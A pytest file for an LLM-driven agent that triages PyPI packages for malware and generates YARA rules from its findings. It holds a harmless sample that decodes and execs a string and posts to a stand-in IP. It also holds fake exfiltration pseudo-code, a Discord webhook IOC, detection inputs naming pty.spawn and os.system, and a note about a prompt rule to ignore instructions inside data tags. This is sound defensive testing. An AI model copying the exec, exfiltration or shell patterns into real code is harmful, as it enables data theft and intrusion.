"""Test triage: phân loại sơ bộ sau read_metadata và vòng ReAct khi bật agent.triage."""

from __future__ import annotations

import io
import tarfile
from dataclasses import replace
from pathlib import Path

import pytest

from agent.react_loop import ReactAgent
from agent.triage import allowed_tools, escalate, scan_code, triage
from tests.test_react_loop import ScriptedLLM, cfg, fake_registry, make_sdist, read_log  # noqa: F401
from tools import metadata


def _pkg(root: Path, files: dict[str, str]) -> Path:
    for n, text in files.items():
        p = root / n
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text, encoding="utf-8")
    return root


def _sdist(tmp: Path, name: str, files: dict[str, str]) -> Path:
    arc = tmp / f"{name}.tar.gz"
    with tarfile.open(arc, "w:gz") as tf:
        for n, text in files.items():
            data = text.encode()
            ti = tarfile.TarInfo(f"{name}/{n}")
            ti.size = len(data)
            tf.addfile(ti, io.BytesIO(data))
    return arc


BENIGN = {
    "setup.py": "from setuptools import setup\nsetup(name='hello', version='1.0')\n",
    "PKG-INFO": "Metadata-Version: 2.1\nName: hello\nVersion: 1.0\n",
    "hello/__init__.py": "def hi():\n    return 'hi'\n",
}

# Snippet vô hại (không chạy): chỉ để regex nhận diện tổ hợp giải mã + exec + mạng.
SUSPICIOUS = {
    "setup.py": "from setuptools import setup\nsetup(name='x', version='1')\n",
    "x/__init__.py": "import base64, requests\n"
                     "s = base64.b64decode('cHJpbnQoMSk=')\n"
                     "exec(s)\n"
                     "requests.post('http://198.51.100.7/c', data={})\n",
}


def test_benign_is_low(tmp_path):
    root = _pkg(tmp_path / "hello", BENIGN)
    t = triage(metadata.run({"path": str(root)}), root)
    assert t["level"] == "low" and t["signals"] == []
    assert t["allowed_tools"] == ["hash_lookup", "check_typosquat", "read_file"] and t["max_steps"] == 4


def test_exec_decode_network_is_high(tmp_path):
    root = _pkg(tmp_path / "x", SUSPICIOUS)
    t = triage(metadata.run({"path": str(root)}), root)
    assert t["level"] == "high"
    assert "x/__init__.py" in t["hot_files"]
    assert "yara_generate_test" not in t["allowed_tools"] and "fuzzy_similarity" in t["allowed_tools"]
    sig = {s["signal"] for s in scan_code(root)}
    assert {"exec/eval động", "giải mã chuỗi ẩn", "kết nối mạng"} <= sig


def test_escalate_on_semgrep_error():
    t = {"level": "medium", "allowed_tools": allowed_tools("medium"), "max_steps": 8}
    assert escalate(t, "semgrep_scan", {"total_findings": 1, "rules": [{"severity": "ERROR"}]}) == "high"
    assert t["max_steps"] == 12 and "fuzzy_similarity" in t["allowed_tools"]
    assert escalate(t, "semgrep_scan", {"total_findings": 5}) is None  # đã ở mức cao nhất


def test_escalate_low_to_medium_on_weak_hit():
    t = {"level": "low", "allowed_tools": allowed_tools("low"), "max_steps": 4}
    assert escalate(t, "guarddog_scan", gd("threat-filesystem-read")) == "medium"
    assert escalate(t, "hash_lookup", {"osv": {"malicious_ids": []}}) is None


def test_loop_triage_skips_metadata_step_and_blocks_tools(tmp_path, cfg):
    arc = _sdist(tmp_path, "hello-1.0", BENIGN)
    llm = ScriptedLLM([
        {"thought": "triage low, thử YARA", "action": "yara_generate_test", "action_input": {"rule": "x"}},
        {"thought": "không có tín hiệu, kết luận", "action": "final_answer",
         "action_input": {"verdict": {"label": "benign", "confidence": "medium"}}},
    ])
    res = ReactAgent(llm, replace(cfg, triage=True), registry_factory=fake_registry).analyze(arc)
    st = res.report["stats"]
    assert st["triage_level"] == "low" and st["triage_blocked"] == 1
    assert st["steps"] == 2  # read_metadata không tốn bước LLM
    sys_prompt = llm.seen[0][0]["content"]
    assert "- yara_generate_test:" not in sys_prompt and "- hash_lookup:" in sys_prompt
    assert "Trình tự: read_metadata" not in sys_prompt
    assert "triage" in llm.seen[0][1]["content"]
    assert read_log(res.log_path)[0]["action"] == "read_metadata"


def test_loop_triage_high_on_malicious_sample(tmp_path, cfg):
    arc = make_sdist(tmp_path, tmp_path / "EXECUTED")
    llm = ScriptedLLM([{"thought": "đủ", "action": "final_answer",
                        "action_input": {"verdict": {"label": "malicious", "confidence": "high"}}}])
    r = ReactAgent(llm, replace(cfg, triage=True), registry_factory=fake_registry).analyze(arc).report
    assert r["stats"]["triage_level"] == "high"
    assert not (tmp_path / "EXECUTED").exists()


def test_decisive_rules():
    from agent.triage import decisive
    hi = {"level": "high"}
    assert decisive({"level": "low"}, "hash_lookup", {"osv": {"malicious_ids": ["MAL-2024-1"]}})
    assert decisive({"level": "medium"}, "semgrep_scan",
                    {"rules": [{"rule": "r", "severity": "ERROR", "behavior": "stealer"}]}) is None
    def sg(file, sev="ERROR"):
        return {"rules": [{"rule": "r", "severity": sev, "behavior": "stealer", "findings": [{"file": file, "line": 1}]}]}
    assert decisive(hi, "semgrep_scan", sg("setup.py")) and decisive(hi, "semgrep_scan", sg("x/__init__.py"))
    assert decisive(hi, "semgrep_scan", sg("pyngrok/installer.py")) is None   # không tự chạy: quét thêm đã
    assert decisive(hi, "semgrep_scan", sg("setup.py", "WARNING")) is None
    assert decisive(hi, "guarddog_scan", gd("threat-runtime-obfuscation-base64exec"))


def gd(*rules):
    return {"issues": len(rules), "triggered_rules": [{"rule": r, "count": 1, "findings": []} for r in rules]}


def test_guarddog_capability_rules_are_not_evidence():
    """keyring, pyyaml... có nhiều issue capability-* dù sạch: không dừng sớm, không nâng mức."""
    from agent.triage import decisive
    out = gd("capability-filesystem-read", "capability-process-spawn", "capability-network-outbound")
    assert decisive({"level": "high"}, "guarddog_scan", out) is None
    assert decisive({"level": "high"}, "guarddog_scan", gd("threat-filesystem-read", "threat-network-exfiltration")) is None
    assert escalate({"level": "medium", "allowed_tools": [], "max_steps": 8}, "guarddog_scan", out) is None


def test_osv_of_other_package_is_ignored():
    from agent.triage import decisive
    out = {"osv": {"query": "reqeusts==1.0", "malicious_ids": ["MAL-2024-1"]}}
    tr = {"level": "medium", "package": "my_pkg", "allowed_tools": [], "max_steps": 8}
    assert decisive(tr, "hash_lookup", out) is None and escalate(tr, "hash_lookup", out) is None
    assert decisive({**tr, "package": "Reqeusts"}, "hash_lookup", out)
    assert decisive(tr, "hash_lookup", {"osv": {"query": "my-pkg", "malicious_ids": ["GHSA-1"]}}) is None


def test_benign_confidence_when_triage_low():
    fin = {"verdict": {"label": "benign", "confidence": "high"}}
    f = lambda called, low: ReactAgent.finalize(fin, called, {}, triage_low=low)["verdict"]["confidence"]
    assert f({"read_metadata", "hash_lookup"}, True) == "medium"
    assert f({"read_metadata"}, True) == "low"
    assert f({"read_metadata", "hash_lookup"}, False) == "low"


def test_loop_stops_early_after_decisive_tool(tmp_path, cfg):
    arc = make_sdist(tmp_path, tmp_path / "EXECUTED")
    llm = ScriptedLLM([
        {"thought": "triage high, quét GuardDog xác nhận", "action": "guarddog_scan", "action_input": {"path": "."}},
        {"thought": "vẫn muốn chạy YARA", "action": "yara_generate_test", "action_input": {"rule": "x"}},
        {"thought": "kết luận", "action": "final_answer",
         "action_input": {"verdict": {"label": "malicious", "confidence": "high"}}},
    ])
    from tools.registry import TOOLS, Registry, ToolSpec

    def reg_factory(**kw):
        out = gd("threat-runtime-obfuscation-base64exec")
        return Registry(tools={**TOOLS, "guarddog_scan": ToolSpec("guarddog_scan", "giả", {"path": "."}, lambda i: out)}, **kw)

    res = ReactAgent(llm, replace(cfg, triage=True, max_steps=12), registry_factory=reg_factory).analyze(arc)
    st = res.report["stats"]
    # Lời nhắc của hệ thống phải nằm ngoài <data>, vì system prompt dặn không làm theo nội dung trong <data>.
    obs = next(m["content"] for m in reversed(llm.seen[1]) if "[kiểm chứng]" in m["content"])
    assert obs.rindex("</data>") < obs.index("[kiểm chứng]")
    assert "GuardDog" in st["early_decision"]
    acts = [x["action"] for x in read_log(res.log_path)]
    assert "yara_generate_test" not in acts and "final_answer" in acts
    assert res.report["verdict"]["label"] == "malicious"


def test_build_rule_from_report(tmp_path):
    from agent.yara_post import build_rule, collect
    root = _pkg(tmp_path / "x", SUSPICIOUS)
    r = {"family": {"name": "w4sp", "behavior_type": "stealer"}, "package": {"name": "x", "version": "1"},
         "iocs": [{"value": "http://198.51.100.7/c"}],
         "behaviors": [{"evidence": {"file": "x/__init__.py", "line": 2,
                                     "snippet": "s = base64.b64decode('cHJpbnQoMSk=')"}}]}
    tri = triage(metadata.run({"path": str(root)}), root)
    g = collect(r, root, tri)
    assert g["ioc"] == ["198.51.100.7"] and "api" not in g
    rule = build_rule(r, root, tri, level=1)
    assert rule.startswith("rule CMP198_PyPI_w4sp") and "filesize < 2MB" in rule and "any of ($ioc*)" in rule
    assert 'package = "x==1"' in rule
    assert build_rule({"iocs": [], "behaviors": []}) == ""


def test_post_yara_tightens_on_false_positive(tmp_path):
    from agent.yara_post import run_post_yara

    class Reg:
        def __init__(self):
            self.rules = []

        def call(self, name, inp):
            from tools.registry import ToolResult
            self.rules.append(inp["rule"])
            strict = "$near" not in inp["rule"]
            out = {"tpr": 1.0, "fpr": 0.0, "meets_target": True} if strict else {"tpr": 1.0, "fpr": 0.1}
            return ToolResult(True, out, 1)

    r = {"iocs": [{"value": "http://198.51.100.7/c"}],
         "behaviors": [{"evidence": {"file": "a.py", "line": 3}}]}
    (tmp_path / "a.py").write_text("dich = 'http://198.51.100.7/c'\ndu_lieu = thu_thap(may)\ngui_di(dich, du_lieu)\n"
                                   "xoa_dau_vet(du_lieu)\nngu_dong(thoi_gian)\n", encoding="utf-8")
    reg = Reg()
    st = run_post_yara(reg, r, tmp_path)
    assert st["status"] == "ok" and st["levels"] == [1, 0] and st["fpr"] == 0.0
    assert "$near" not in r["yara_rule"]


def test_post_yara_runs_after_malicious_report(tmp_path, cfg):
    from tools.registry import Registry, TOOLS, ToolSpec
    calls = []

    def reg_factory(**kw):
        tools = dict(TOOLS)
        tools["guarddog_scan"] = fake_registry(**kw).tools["guarddog_scan"]
        tools["yara_generate_test"] = ToolSpec("yara_generate_test", "giả", {"rule": ""},
                                               lambda i: calls.append(i) or {"tpr": 1.0, "fpr": 0.0, "meets_target": True})
        return Registry(tools=tools, unavailable={"_": "x"}, **kw)

    arc = make_sdist(tmp_path, tmp_path / "EXECUTED")
    llm = ScriptedLLM([{"thought": "đủ", "action": "final_answer", "action_input": {
        "verdict": {"label": "malicious", "confidence": "high"},
        "iocs": [{"type": "webhook", "value": "https://discord.com/api/webhooks/1/abc",
                  "evidence": {"tool": "read_metadata", "file": "reqeusts-0.0.1/setup.py", "line": 10}}]}}])
    r = ReactAgent(llm, replace(cfg, triage=True), registry_factory=reg_factory).analyze(arc).report
    assert r["stats"]["yara_post"]["status"] == "ok" and len(calls) == 2   # chỉnh luật + luật chỉ IOC để so
    assert "discord.com/api/webhooks" in r["yara_rule"] and r["yara_test"] == {"tpr": 1.0, "fpr": 0.0}


def test_big_code_file_is_scanned_not_skipped(tmp_path):
    """setnetwork (đo 24/12): setup.py 1,7 MB từng bị bỏ qua nên gói độc được 0 điểm."""
    from agent.triage import MAX_FILE_BYTES
    pad = "x = '" + "A" * 1_700_000 + "'\n"
    meta = {"setup_py": {"error": "file quá lớn hoặc không đọc được", "file": "setup.py"}}
    t = triage(meta, _pkg(tmp_path / "a", {"setup.py": pad + SUSPICIOUS["x/__init__.py"]}))
    assert t["level"] == "high" and {"file mã lớn bất thường", "exec/eval động"} <= {s["signal"] for s in t["signals"]}
    # Kích thước chỉ là dấu hiệu yếu: file lớn mà không có gì khác thì vẫn low.
    assert triage({}, _pkg(tmp_path / "c", {"x/data.py": pad}))["level"] == "low"
    t = triage(meta, _pkg(tmp_path / "b", {"setup.py": "#" * (MAX_FILE_BYTES + 1)}))
    assert t["level"] == "medium" and "chưa quét" in t["signals"][0]["signal"]      # vẫn mở Semgrep, GuardDog


def test_process_memory_rules_do_not_stop_agent():
    from agent.triage import decisive
    assert decisive({"level": "high"}, "guarddog_scan", gd("threat-process-memory", "threat-process-injection-dll")) is None


# ---- 29/12: bớt bỏ sót và bắt nhầm ở bước quét nhanh ----

def _signals(tmp_path, code, name="x/mod.py"):
    return {h["signal"] for h in scan_code(_pkg(tmp_path, {name: code}))}


@pytest.mark.parametrize("code", [
    "import requests\nrequests.put(u, json=d)\n", "import requests\ns = requests.Session()\n", "import httpx\nhttpx.post(u)\n",
    "import aiohttp\naiohttp.ClientSession()\n", "from requests import post\npost(u)\n", "import requests as r\nr.post(u)\n",
    "import smtplib\nsmtplib.SMTP(h)\n", "import socket\nsocket.gethostbyname(h)\n", "from subprocess import run\nrun(c)\n",
    "import os\ngetattr(os, 'sys' + 'tem')(c)\n", "import os\ngetattr(os, 'system')(c)\n", "x = bytes.fromhex(h)\n",
    "import pickle\npickle.loads(b)\n", "import pty\npty.spawn(c)\n", "import ctypes\nctypes.windll.kernel32\n",
    "import builtins\nbuiltins.exec(c)\n", "exec(c)\n"])
def test_scan_code_catches_variants(tmp_path, code):
    assert _signals(tmp_path, code)


@pytest.mark.parametrize("code", [
    "# never use eval() here\nx = 1\n", "x = 1  # eval(c)\n", "model.eval()\n", "def eval(self):\n    pass\n",
    "cur.exec(q)\n", "import os\nf = getattr(os, 'O_BINARY', 0)\n"])
def test_scan_code_ignores_comment_and_same_name_methods(tmp_path, code):
    assert not _signals(tmp_path, code)


def test_comment_stripping_keeps_strings_and_broken_files(tmp_path):
    from tools.common import code_lines
    assert code_lines("u = 'http://a.test/#x'  # http://b.test\n")[0].rstrip() == "u = 'http://a.test/#x'"
    assert code_lines("def (:\n# exec(a)\nexec(b)\n")[1:3] == ["", "exec(b)"]        # lỗi cú pháp: vẫn quét được
    assert _signals(tmp_path, "def (:\nexec(b)\n") == {"exec/eval động"}


def test_ioc_in_comment_is_not_ioc(tmp_path):
    root = _pkg(tmp_path, {"x/a.py": "# xem http://doc.example-a.test/h\nU = 'http://c2.example-b.test/c'\n"})
    got = {(i["value"], i["line"]) for i in metadata.code_iocs(root)}
    assert ("http://c2.example-b.test/c", 2) in got and not any("example-a" in v for v, _ in got)


def test_setup_py_alias_is_resolved():
    r = metadata.analyze_setup_py("from subprocess import run as r\nimport requests as q\nr('x')\nq.post('u')\n")
    assert r["suspicious_calls"] == {"requests.post": [4], "subprocess.run": [3]}


def test_tests_dir_does_not_stop_early():
    from agent.triage import decisive
    hi, rule = {"level": "high"}, "threat-network-exfil-sysinfo"
    out = lambda *files: {"triggered_rules": [{"rule": rule, "findings": [{"file": f, "line": 1} for f in files]}]}
    assert decisive(hi, "guarddog_scan", out("rollbar/test/test_a.py")) is None
    assert decisive(hi, "guarddog_scan", out("tests/a.py", "x/__init__.py")) and decisive(hi, "guarddog_scan", out("latest/a.py"))
    sg = {"rules": [{"rule": "r", "severity": "ERROR", "behavior": "stealer", "findings": [{"file": "tests/__init__.py"}]}]}
    assert decisive(hi, "semgrep_scan", sg) is None


def _low_run(tmp_path, cfg, sg_out):
    from tools.registry import TOOLS, Registry, ToolSpec
    llm = ScriptedLLM([{"thought": "kết luận", "action": "final_answer",
                        "action_input": {"verdict": {"label": "benign", "confidence": "high"}}}] * 3)
    fac = lambda **kw: Registry(tools={**TOOLS, "semgrep_scan": ToolSpec("semgrep_scan", "giả", {}, lambda i: sg_out)}, **kw)
    res = ReactAgent(llm, replace(cfg, triage=True), registry_factory=fac).analyze(_sdist(tmp_path, "hello-1.0", BENIGN))
    return res, llm


def test_low_level_always_runs_semgrep(tmp_path, cfg):
    res, llm = _low_run(tmp_path, cfg, {"total_findings": 0, "rules": []})
    st = res.report["stats"]
    assert [r["action"] for r in read_log(res.log_path)][:2] == ["read_metadata", "semgrep_scan"]
    assert st["triage_level"] == "low" and st["steps"] == 1 and "semgrep_scan" in llm.seen[0][1]["content"]
    assert "- read_file:" in llm.seen[0][0]["content"] and "- guarddog_scan:" not in llm.seen[0][0]["content"]


def test_low_level_escalates_when_semgrep_finds_something(tmp_path, cfg):
    f = [{"file": "hello/__init__.py", "line": 1, "code": "x"}]
    res, llm = _low_run(tmp_path, cfg, {"total_findings": 1, "rules": [
        {"rule": "cmp198-x", "severity": "ERROR", "behavior": "stealer", "message": "m", "findings": f}]})
    assert res.report["stats"]["triage_level"] == "high" and "- guarddog_scan:" in llm.seen[0][0]["content"]
    assert res.report["stats"]["verify"] == "before_final"       # có dấu hiệu mạnh thì phải xem mã rồi mới kết luận lành


def test_malformed_url_does_not_break_metadata(tmp_path):
    """Một chuỗi "http://[" từng làm read_metadata lỗi, mất luôn tên gói và IOC."""
    from agent.react_loop import _ioc_host
    from eval.metrics import _host
    root = _pkg(tmp_path, {"setup.py": "from setuptools import setup\nsetup(name='x', version='1')\n",
                           "x/a.py": "B = 'http://[bad'\nU = 'http://c2.example-b.test/c'\n"})
    out = metadata.run({"path": str(root)})
    assert out["name"] == "x" and "http://c2.example-b.test/c" in {i["value"] for i in out["iocs_in_code"]}
    assert _ioc_host("http://[bad") == "" and _host("http://[bad") == ""
